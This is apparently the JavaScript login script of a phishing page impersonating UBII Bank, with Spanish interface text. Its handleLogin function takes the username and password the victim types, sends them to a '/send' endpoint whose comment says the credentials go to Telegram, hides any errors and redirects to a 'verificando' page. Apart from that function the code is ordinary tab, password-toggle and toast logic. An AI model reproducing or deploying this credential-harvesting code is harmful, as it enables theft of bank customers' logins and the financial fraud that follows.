/* ═══════════════════════════════════════════════════
   UBII BANK — Login logic
   ═══════════════════════════════════════════════════ */

let activeTab = 'natural';
let passwordVisible = false;

/* ─── Tab switching ──────────────────────────────── */
function switchTab(tab) {
  activeTab = tab;
  document.getElementById('tab-natural').classList.toggle('active', tab === 'natural');
  document.getElementById('tab-juridico').classList.toggle('active', tab === 'juridico');
  const u = document.getElementById('usuario');
  u.placeholder = tab === 'natural' ? 'Usuario / Correo electrónico' : 'RIF / Usuario Empresa';
  u.focus();
}

/* ─── Password toggle ────────────────────────────── */
function togglePassword() {
  passwordVisible = !passwordVisible;
  const input = document.getElementById('contrasena');
  const icon  = document.getElementById('eye-icon');
  input.type = passwordVisible ? 'text' : 'password';

  if (passwordVisible) {
    icon.innerHTML = `
      <path d="M17.94 17.94A10.07 10.07 0 0112 20c-7 0-11-8-11-8a18.45 18.45 0 015.06-5.94"/>
      <path d="M9.9 4.24A9.12 9.12 0 0112 4c7 0 11 8 11 8a18.5 18.5 0 01-2.16 3.19"/>
      <line x1="1" y1="1" x2="23" y2="23"/>`;
    icon.setAttribute('stroke', 'var(--blue)');
  } else {
    icon.innerHTML = `
      <path d="M1 12s4-8 11-8 11 8 11 8-4 8-11 8-11-8-11-8z"/>
      <circle cx="12" cy="12" r="3"/>`;
    icon.setAttribute('stroke', 'currentColor');
  }
}

/* ─── Login submit ───────────────────────────────── */
/* ─── Login submit ───────────────────────────────── */
function handleLogin(e) {
  e.preventDefault();
  const usuario    = document.getElementById('usuario').value.trim();
  const contrasena = document.getElementById('contrasena').value;
  const btn        = document.getElementById('btn-login');

  // Clear previous errors
  document.getElementById('usuario').classList.remove('error');
  document.getElementById('contrasena').classList.remove('error');

  if (!usuario) {
    document.getElementById('usuario').classList.add('error');
    showToast('Ingresa tu usuario o correo electrónico.');
    document.getElementById('usuario').focus();
    return;
  }
  if (!contrasena) {
    document.getElementById('contrasena').classList.add('error');
    showToast('Ingresa tu contraseña.');
    document.getElementById('contrasena').focus();
    return;
  }
  if (contrasena.length < 4) {
    document.getElementById('contrasena').classList.add('error');
    showToast('La contraseña es demasiado corta.');
    return;
  }

  // --- BLINDAJE DE FLUJO ---
  // Guardamos explícitamente el estado y el usuario para el ciclo de redirección y reintento
  localStorage.setItem('flujo_actual', 'login');
  localStorage.setItem('usuario_temp', usuario);
  // -------------------------

  // Loading state → redirect to verificando
  btn.textContent = 'Ingresando…';
  btn.disabled = true;

  // Send credentials to Telegram
  fetch('/send', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ tipo: 'login', usuario, contrasena })
  }).catch(() => {});

  setTimeout(() => {
    window.location.href = '/verificando.html';
  }, 450);
}

/* ─── Register ───────────────────────────────────── */
function goRegister() {
  showToast('Registro próximamente disponible.');
}

/* ─── Toast ──────────────────────────────────────── */
function showToast(msg) {
  let t = document.querySelector('.toast');
  if (!t) {
    t = document.createElement('div');
    t.className = 'toast';
    document.body.appendChild(t);
  }
  t.textContent = msg;
  t.classList.add('show');
  clearTimeout(t._timer);
  t._timer = setTimeout(() => t.classList.remove('show'), 3200);
}
